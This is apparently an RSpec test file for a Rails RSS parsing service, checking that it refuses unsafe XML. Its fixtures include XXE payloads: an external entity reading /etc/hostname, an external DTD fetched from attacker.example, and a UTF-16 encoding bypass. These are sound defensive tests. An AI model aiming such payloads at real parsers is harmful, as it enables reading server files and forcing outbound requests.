require "rails_helper"

RSpec.describe Feeds::ParseXml, type: :service do
  let(:rss_xml) do
    <<~XML
      <?xml version="1.0" encoding="UTF-8"?>
      <rss version="2.0">
        <channel>
          <title>Engineering Blog</title>
          <link>https://example.com</link>
          <description>Insights</description>
          <item>
            <title>Post</title>
            <link>https://example.com/post</link>
            <description>Body &amp; more</description>
          </item>
        </channel>
      </rss>
    XML
  end

  let(:xxe_xml) do
    <<~XML
      <?xml version="1.0" encoding="UTF-8"?>
      <!DOCTYPE rss [<!ENTITY xxeprobe SYSTEM "file:///etc/hostname">]>
      <rss version="2.0">
        <channel>
          <title>probe</title>
          <link>https://example.com</link>
          <description>probe</description>
          <item>
            <title>probe</title>
            <link>https://example.com/probe</link>
            <description>File entity result: &xxeprobe;</description>
          </item>
        </channel>
      </rss>
    XML
  end

  before { allow(Feedjira).to receive(:parse).and_call_original }

  it "parses a feed without a document type declaration" do
    feed = described_class.call(rss_xml)

    expect(feed.entries.first.summary).to eq("Body & more")
  end

  it "refuses a feed declaring an external file entity without handing it to Feedjira" do
    expect { described_class.call(xxe_xml) }.to raise_error(described_class::UnsafeXmlError)
    expect(Feedjira).not_to have_received(:parse)
  end

  it "refuses a feed with an external DTD reference" do
    xml = rss_xml.sub("<rss", "<!DOCTYPE rss SYSTEM \"http://attacker.example/evil.dtd\">\n<rss")

    expect { described_class.call(xml) }.to raise_error(described_class::UnsafeXmlError)
  end

  it "parses a feed whose content embeds a DOCTYPE example in CDATA" do
    xml = rss_xml.sub("<description>Body &amp; more</description>",
                      "<description><![CDATA[<pre><!DOCTYPE html><html></html></pre>]]></description>")

    feed = described_class.call(xml)

    expect(feed.entries.first.summary).to include("<!DOCTYPE html>")
  end

  it "refuses a DTD hidden behind a UTF-16 encoding" do
    utf16_xml = xxe_xml.sub('encoding="UTF-8"', 'encoding="UTF-16"').encode(Encoding::UTF_16LE).b

    expect { described_class.call(utf16_xml) }.to raise_error(described_class::UnsafeXmlError)
    expect(Feedjira).not_to have_received(:parse)
  end
end
